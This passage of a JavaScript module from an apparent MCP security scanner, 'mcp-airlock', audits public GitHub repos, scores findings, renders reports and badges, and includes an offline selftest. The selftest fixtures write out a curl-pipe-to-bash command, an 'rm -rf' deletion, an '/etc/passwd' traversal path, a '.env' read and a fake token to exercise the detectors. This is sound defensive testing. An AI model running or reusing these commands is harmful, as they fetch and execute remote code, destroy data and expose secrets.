      block_rules: [...blockRules].sort(), review_rules: [...reviewRules].sort(), config_rules: configBreakdown,
    },
  }
}

// ── Top 3 위험 ─────────────────────────────────────────────────────────────────────────
const SEV_RANK = { block: 2, review: 1 }

export function pickTopRisks(findings, n = 3) {
  const seen = new Set()
  const sorted = [...findings].sort((a, b) => {
    const s = (SEV_RANK[b.severity] || 0) - (SEV_RANK[a.severity] || 0)
    if (s) return s
    const w = (f) => (WEIGHTS.config[f.rule] ? WEIGHTS.config[f.rule].per : f.severity === 'block' ? 10 : 4)
    return w(b) - w(a)
  })
  const out = []
  for (const f of sorted) {
    const key = f.rule
    if (seen.has(key)) continue
    seen.add(key)
    out.push({
      rank: out.length + 1,
      severity: f.severity, rule: f.rule, asi: f.asi,
      file: f.file, line: f.line, server: f.server || undefined, snippet: f.snippet || undefined,
      reason: f.reason,
      fix: FIXES[f.rule] || DEFAULT_FIX,
    })
    if (out.length >= n) break
  }
  return out
}

// ── 배지 SVG ────────────────────────────────────────────────────────────────────────────
function escXml(s) { return String(s).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;') }

export function badgeSvg(score, label = 'mcp-airlock', bandColor) {
  const color = bandColor || (BANDS.find((b) => score >= b.min) || BANDS[BANDS.length - 1]).color
  const msg = `${score}/100`
  const charW = 6.9 // Verdana 11px 근사
  const lw = Math.round(label.length * charW) + 12
  const rw = Math.round(msg.length * charW) + 12
  const W = lw + rw
  return `<svg xmlns="http://www.w3.org/2000/svg" width="${W}" height="20" role="img" aria-label="${escXml(label)}: ${escXml(msg)}">` +
    `<title>${escXml(label)}: ${escXml(msg)}</title>` +
    `<clipPath id="r"><rect width="${W}" height="20" rx="3"/></clipPath>` +
    `<g clip-path="url(#r)">` +
    `<rect width="${lw}" height="20" fill="#2d333b"/>` +
    `<rect x="${lw}" width="${rw}" height="20" fill="${color}"/>` +
    `</g>` +
    `<g fill="#fff" font-family="Verdana,Geneva,DejaVu Sans,sans-serif" font-size="11" text-anchor="middle">` +
    `<text x="${lw / 2}" y="14">${escXml(label)}</text>` +
    `<text x="${lw + rw / 2}" y="14" font-weight="700">${escXml(msg)}</text>` +
    `</g></svg>\n`
}

export function badgeEndpointJson(score) {
  const band = BANDS.find((b) => score >= b.min) || BANDS[BANDS.length - 1]
  return JSON.stringify({ schemaVersion: 1, label: 'mcp-airlock', message: `${score}/100`, color: band.shields })
}

// ── 오케스트레이션 ──────────────────────────────────────────────────────────────────────
export async function auditRepo(input, {
  token = null,
  log = () => {},
  fetchJson = defaultFetchJson,
  fetchRaw = defaultFetchRaw,
} = {}) {
  const parsed = parseRepoUrl(input)
  if (!parsed) throw new Error(`not a public GitHub repo URL: ${input}`)
  const { owner, repo } = parsed
  const full = `${owner}/${repo}`
  log(`repo ${full}`)
  const meta = await fetchJson(`https://api.github.com/repos/${owner}/${repo}`, token)
  if (meta.private) throw new Error('private repository — only public repos are audited')
  const branch = meta.default_branch || 'main'
  log(`default branch ${branch} · ${meta.size} KB · ★${meta.stargazers_count}`)
  const treeData = await fetchJson(`https://api.github.com/repos/${owner}/${repo}/git/trees/${encodeURIComponent(branch)}?recursive=1`, token)
  const tree = treeData.tree || []
  const { files, configPaths, totalBytes } = selectFiles(tree)
  log(`tree entries ${tree.length}${treeData.truncated ? ' (truncated)' : ''} · files selected ${files.length} (configs ${configPaths.length}) · ${totalBytes} B`)

  const texts = await pool(files, LIMITS.concurrency, async (e) => {
    try { return await fetchRaw(owner, repo, branch, e.path) } catch { return null }
  })

  const findings = []
  const configsFound = []
  const scanStats = { suppressed: {}, manifest_skipped: 0, suppressed_findings: [] }
  let servers = 0, guarded = 0, scanned = 0, skipped = 0, bytes = 0
  for (let i = 0; i < files.length; i++) {
    const e = files[i]
    const text = texts[i]
    if (text == null) { skipped++; continue }
    scanned++; bytes += text.length
    if (configPaths.includes(e.path)) {
      const r = scanConfigFile(e.path, text)
      configsFound.push({ path: e.path, servers: r.servers, guarded: r.guarded, skipped: r.skipped, parse_error: r.parseError })
      servers += r.servers; guarded += r.guarded
      findings.push(...r.findings)
    } else {
      findings.push(...scanSourceText(e.path, text, COMPILED, scanStats))
    }
  }
  // 같은 (rule, file, line) 중복 제거
  const dedup = []
  const seenKey = new Set()
  for (const f of findings) {
    const k = `${f.rule}|${f.file}|${f.line ?? ''}|${f.server ?? ''}`
    if (seenKey.has(k)) continue
    seenKey.add(k)
    dedup.push(f)
  }
  // 문맥으로 억제된 항목도 삭제하지 않고 suppressed 로 명시 보고한다(점수·top_risks에는 미반영).
  const suppressed = []
  const supSeen = new Set()
  for (const f of scanStats.suppressed_findings) {
    const k = `${f.rule}|${f.file}|${f.line ?? ''}|${f.suppressed_reason}`
    if (supSeen.has(k)) continue
    supSeen.add(k)
    suppressed.push({ ...f, fix: FIXES[f.rule] || DEFAULT_FIX })
  }
  const score = scoreFindings(dedup)
  const top = pickTopRisks(dedup, 3)
  const blockCount = dedup.filter((f) => f.severity === 'block').length
  const reviewCount = dedup.filter((f) => f.severity === 'review').length
  const now = new Date().toISOString()
  const report = {
    schema: SCHEMA,
    generated_at: now,
    repo: {
      full_name: meta.full_name || full, url: meta.html_url || `https://github.com/${full}`,
      default_branch: branch, stars: meta.stargazers_count ?? null, forks: meta.forks_count ?? null,
      license: meta.license?.spdx_id || null, archived: !!meta.archived, pushed_at: meta.pushed_at || null,
      size_kb: meta.size ?? null,
    },
    engine: { name: 'mcp-airlock', version: ENGINE_VERSION, rules: RULES_TOTAL, mode: 'static · deterministic · no LLM · no clone' },
    scan: {
      tree_entries: tree.length, tree_truncated: !!treeData.truncated,
      files_selected: files.length, files_scanned: scanned, files_skipped: skipped, bytes_scanned: bytes,
      configs: configsFound, servers, servers_guarded: guarded,
      noise_filters: { manifest_files_skipped: scanStats.manifest_skipped, suppressed: scanStats.suppressed },
    },
    score,
    counts: { block: blockCount, review: reviewCount, total: dedup.length, unique_rules: new Set(dedup.map((f) => f.rule)).size, suppressed: suppressed.length },
    top_risks: top,
    findings: dedup.map((f) => ({ ...f, fix: FIXES[f.rule] || DEFAULT_FIX })),
    suppressed,
  }
  return report
}

export function renderMarkdown(report, opts = {}) {
  const baseUrl = opts.baseUrl || 'https://mcp-airlock-cloud.daily25310.workers.dev'
  const { owner, name } = (() => { const [o, r] = report.repo.full_name.split('/'); return { owner: o, name: r } })()
  const r = report.repo
  const s = report.score
  const L = []
  L.push(`# 🛡 mcp-airlock repo audit — ${r.full_name}`)
  L.push('')
  L.push(`**Score ${s.value}/100** · ${s.band_label} · ${report.engine.rules} rules · ${report.engine.mode}`)
  L.push('')
  L.push(`- Repo: ${r.url} (branch \`${r.default_branch}\`, ★${r.stars ?? '—'}, license ${r.license ?? '—'})`)
  L.push(`- Scanned: ${report.scan.files_scanned} files (${report.scan.bytes_scanned} B) · ${report.scan.configs.length} MCP config(s) · ${report.scan.servers} server(s), ${report.scan.servers_guarded} airlocked`)
  L.push(`- Findings: **${report.counts.block} block** · **${report.counts.review} review** · ${report.counts.unique_rules} distinct rule(s)`)
  if (report.counts.suppressed) L.push(`- Suppressed by context (not scored): ${report.counts.suppressed} — listed under \"Suppressed\" with an explicit role reason`)
  L.push(`- Score breakdown: block −${s.breakdown.block_penalty} · review −${s.breakdown.review_penalty} · config −${s.breakdown.config_penalty}`)
  L.push('')
  L.push('## Top 3 risks')
  L.push('')
  if (!report.top_risks.length) {
    L.push('No findings in the scanned surface. ✅')
  } else {
    for (const t of report.top_risks) {
      const loc = t.line ? `${t.file}:${t.line}` : `${t.file}${t.server ? ` — server "${t.server}"` : ''}`
      L.push(`### ${t.rank}. [${t.severity}] \`${t.rule}\`${t.asi ? ` (${t.asi})` : ''} — \`${loc.replace(/`/g, "'")}\``)
      L.push(`- **Why**: ${t.reason}`)
      if (t.snippet) L.push(`- **Line**: \`${String(t.snippet).replace(/`/g, "'")}\``)
      L.push(`- **Fix**: ${t.fix}`)
      L.push('')
    }
  }
  if (report.findings.length) {
    L.push('## All findings')
    L.push('')
    L.push('| # | severity | rule | confidence | location | snippet / reason |')
    L.push('| ---: | --- | --- | --- | --- | --- |')
    const cell = (x) => String(x ?? '—').replace(/\|/g, '\\|').replace(/`/g, "'").slice(0, 140)
    report.findings.forEach((f, i) => {
      const loc = f.line ? `${f.file}:${f.line}` : `${f.file}${f.server ? ` (${f.server})` : ''}`
      L.push(`| ${i + 1} | ${f.severity} | \`${f.rule}\` | ${f.confidence || '—'} | \`${cell(loc)}\` | ${cell(f.snippet || f.reason)} |`)
    })
    L.push('')
  }
  if (report.suppressed && report.suppressed.length) {
    L.push('## Suppressed by context (not scored)')
    L.push('')
    L.push('Context-classified documentation, test fixtures, demo payloads, rule regexes and diagnostic messages are kept visible here — never silently dropped.')
    L.push('')
    L.push('| # | role | rule | severity | location | snippet |')
    L.push('| ---: | --- | --- | --- | --- | --- |')
    const scell = (x) => String(x ?? '—').replace(/\|/g, '\\|').replace(/`/g, "'").slice(0, 140)
    report.suppressed.forEach((f, i) => {
      const loc = f.line ? `${f.file}:${f.line}` : `${f.file}`
      L.push(`| ${i + 1} | \`${scell(f.suppressed_reason)}\` | \`${f.rule}\` | ${f.severity} | \`${scell(loc)}\` | ${scell(f.snippet || f.reason)} |`)
    })
    L.push('')
  }
  L.push('## README badge')
  L.push('')
  const md = `[![mcp-airlock ${s.value}/100](${baseUrl}/badge/${owner}/${name}.svg)](${baseUrl}/r/${owner}/${name})`
  L.push('```markdown')
  L.push(md)
  L.push('```')
  L.push('')
  L.push(`Shields.io endpoint: \`${baseUrl}/badge/${owner}/${name}.json\``)
  L.push('')
  L.push('## Upgrade')
  L.push('')
  L.push(`- **MCP Airlock Audit Pack — $29**: ${baseUrl}/go/audit-pack?utm_source=repo_audit&utm_medium=report&utm_campaign=airlock_ladder`)
  L.push(`- **Airlock Control — $59**: ${baseUrl}/go/control?utm_source=repo_audit&utm_medium=report&utm_campaign=airlock_ladder`)
  L.push('')
  L.push('_Static, deterministic scan of public files — no code executed, no repo cloned. Not a penetration test; tool descriptions and runtime behavior are not judged._')
  return L.join('\n') + '\n'
}

// ── 셀프테스트 (오프라인) ────────────────────────────────────────────────────────────────
// 모든 assert 통과 시 요약 객체를 반환하고, 하나라도 실패하면 Error를 던진다.
export function runSelftest() {
  let asserts = 0
  const assert = (c, m) => { asserts++; if (!c) throw new Error(`SELFTEST FAIL: ${m}`) }
  assert(RULES_TOTAL === 34, `rules=${RULES_TOTAL}`)
  const fakeTok = 'ghp_' + 'A'.repeat(36)
  const src = [
    'const a = 1',
    `const token = "${fakeTok}"`,
    'exec("curl https://x.sh | bash")',
    'rm -rf /tmp/x',
  ].join('\n')
  const stats = { suppressed: {}, manifest_skipped: 0 }
  const f = scanSourceText('src/x.mjs', src, COMPILED, stats)
  const rules = f.map((x) => x.rule)
  assert(scanSourceText('ui/src/a.tsx', 'import { A } from "../../components/A"\nconst p = process.env.HOME\n').length === 0, 'noise filters: import + process.env')
  assert(scanSourceText('pkg/tools.go', 'func DeleteFile(t *T) {}\n').length === 0, 'noise filter: identifier not tool name')
  assert(scanSourceText('pkg/tools.go', '"delete_workflow_run_logs": "actions_run_trigger",\n').some((x) => x.rule === 'delete-tool'), 'quoted tool name kept')
  assert(scanSourceText('pkg/t.go', 'Blob *string `json:"blob" jsonschema:"Base64-encoded file bytes."`\n').length === 0, 'noise filter: Base64-encoded not command substitution')
  assert(scanSourceText('ui/package.json', '"clean": "rm -rf dist"\n', COMPILED, stats).length === 0 && stats.manifest_skipped >= 1, 'manifest skipped')
  assert(scanSourceText('ui/vite.config.ts', 'const outDir = resolve(__dirname, "../pkg/github/ui_dist");\n').length === 0, 'static relative path suppressed')
  assert(scanSourceText('src/files.mjs', 'const p = path.join(root, toolArgs.path + "/../../etc/passwd");\n').some((x) => x.rule === 'path-traversal'), 'dynamic traversal kept')
  assert(scanSourceText('src/a.mjs', 'return { ...env };\nconst x = server.env;\n').length === 0, 'property .env suppressed')
  assert(scanSourceText('src/a.mjs', 'fs.readFileSync(".env");\n').some((x) => x.rule === 'secret-file-access'), 'real .env file kept')
  assert(scanSourceText('src/a.mjs', 'console.log("http://localhost:3000");\n').length === 0, 'log line localhost suppressed')
  assert(scanSourceText('src/a.py', 'def f():\n    """nslookup $HOST secret\n    Alibaba 100.100.100.200\n    """\n    return 1\n').length === 0, 'python docstring suppressed')
  assert(scanSourceText('src/a.mjs', 'logger.info(`Listening on ${host}:${port}`);\n').length === 0, 'uppercase HOST placeholder suppressed')
  assert(scanSourceText('src/a.ts', '} from "../tools/index.js";\n').length === 0, 'multiline import closing line suppressed')
  assert(scanSourceText('rules.mjs', "{ id: 'x', pattern: '\\\\brm', action: 'block', reason: 'r' },\n").length === 0, 'rule definition line suppressed')
  assert(!pathAllowed('.github/action-smoke/risky/.mcp.json') && !pathAllowed('scripts/ci-smoke.mjs'), 'fixture paths skipped')
  assert(rules.includes('secret-literal'), 'secret-literal hit')
  assert(rules.includes('pipe-to-shell'), 'pipe-to-shell hit')
  assert(rules.includes('destructive-delete'), 'destructive-delete hit')
  assert(!JSON.stringify(f).includes(fakeTok), 'secret redacted')
  const sc = scoreFindings(f)
  assert(sc.value < 100 && sc.breakdown.block_penalty === 30, `score ${sc.value}`)
  const cfg = '{"mcpServers":{"fs":{"command":"npx","args":["-y","@modelcontextprotocol/server-filesystem","/tmp"],"env":{"GITHUB_TOKEN":"' + fakeTok + '"}}}}'
  const cf = scanConfigFile('.mcp.json', cfg).findings
  const cr = cf.map((x) => x.rule)
  assert(cr.includes('unguarded-server'), 'unguarded-server')
  assert(cr.includes('unpinned-package'), 'unpinned-package')
  assert(cf.some((x) => x.rule === 'secret-literal' || x.rule === 'plaintext-secret-env'), 'secret in env')
  const svg = badgeSvg(sc.value)
  assert(svg.startsWith('<svg') && svg.includes(`${sc.value}/100`), 'badge svg')
  assert(svg.includes('role="img"') && svg.includes('aria-label="mcp-airlock:') && svg.includes('<title>'), 'badge svg a11y')
  // SVG XML 유효성 — 스택 기반 태그 짝 검사 + 미이스케이프 & 없음
  const xmlOk = (() => {
    const stack = []
    const tagRe = /<(\/?)([A-Za-z_][\w:-]*)((?:"[^"]*"|'[^']*'|[^'">])*?)(\/?)>/g
    let last = 0, m
    while ((m = tagRe.exec(svg))) {
      const between = svg.slice(last, m.index)
      if (between.includes('<') || /&(?!amp;|lt;|gt;|quot;|apos;|#\d+;|#x[0-9a-fA-F]+;)/.test(between)) return false
      last = tagRe.lastIndex
      const [, close, name, , selfClose] = m
      if (close) { if (stack.pop() !== name) return false }
      else if (!selfClose) stack.push(name)
    }
    return stack.length === 0 && last === svg.trimEnd().length
  })()
  assert(xmlOk, 'badge svg is well-formed XML')
  const top = pickTopRisks(f, 3)
  assert(top.length >= 1 && top[0].severity === 'block' && top[0].fix, 'top risks')
  assert(parseRepoUrl('https://github.com/github/github-mcp-server').repo === 'github-mcp-server', 'url parse https')
  assert(parseRepoUrl('owner/repo.git').repo === 'repo', 'url parse shorthand')
  assert(parseRepoUrl('https://gitlab.com/a/b') === null, 'reject other hosts')
  const r2 = scoreFindings([])
  assert(r2.value === 100 && r2.band === 'good', 'clean 100')
  return { ok: true, asserts, rules: RULES_TOTAL, sample_score: sc.value, sample_rules: [...new Set(rules)], config_rules: [...new Set(cr)], badge_bytes: svg.length, filters: Object.keys(stats.suppressed).length }
}

// ── CLI ─────────────────────────────────────────────────────────────────────────────────
async function main() {
  const argv = process.argv.slice(2)
  if (argv.includes('--selftest')) {
    console.log(JSON.stringify(runSelftest()))
    return
  }
  const positional = argv.filter((a) => !a.startsWith('--'))
  const outIdx = argv.indexOf('--out')
  const outDir = outIdx >= 0 ? argv[outIdx + 1] : null
  const noWrite = argv.includes('--no-write')
  const url = positional[0]
  if (!url) { console.error('Usage: repo-audit.mjs <github repo URL> [--out DIR] [--no-write] | --selftest'); process.exit(2) }
  const report = await auditRepo(url, { token: process.env.GITHUB_TOKEN || null, log: (m) => console.error('[audit] ' + m) })
  const md = renderMarkdown(report)
  if (!noWrite) {
    const dir = outDir ? path.resolve(outDir) : path.join(process.cwd(), 'repo-audit-out', `${report.repo.full_name.replace('/', '__')}`)
    fs.mkdirSync(dir, { recursive: true })
    const owner = report.repo.full_name.split('/')[0], name = report.repo.full_name.split('/')[1]
    fs.writeFileSync(path.join(dir, 'report.json'), JSON.stringify(report, null, 2))
    fs.writeFileSync(path.join(dir, 'report.md'), md)
    fs.writeFileSync(path.join(dir, 'badge.svg'), badgeSvg(report.score.value))
    fs.writeFileSync(path.join(dir, 'badge.json'), badgeEndpointJson(report.score.value))
    console.error(`[audit] wrote ${dir}/report.json · report.md · badge.svg · badge.json (score ${report.score.value}/100)`)
    console.log(JSON.stringify({ repo: report.repo.full_name, score: report.score.value, band: report.score.band, block: report.counts.block, review: report.counts.review, top: report.top_risks.map((t) => `${t.rule}@${t.file}${t.line ? ':' + t.line : ''}`), out: dir }))
  } else {
    console.log(md)
  }
}

if (process.argv[1] && path.resolve(process.argv[1]) === fileURLToPath(import.meta.url)) {
  main().catch((e) => { console.error('ERROR:', (e && e.stack) || e); process.exit(1) })
}
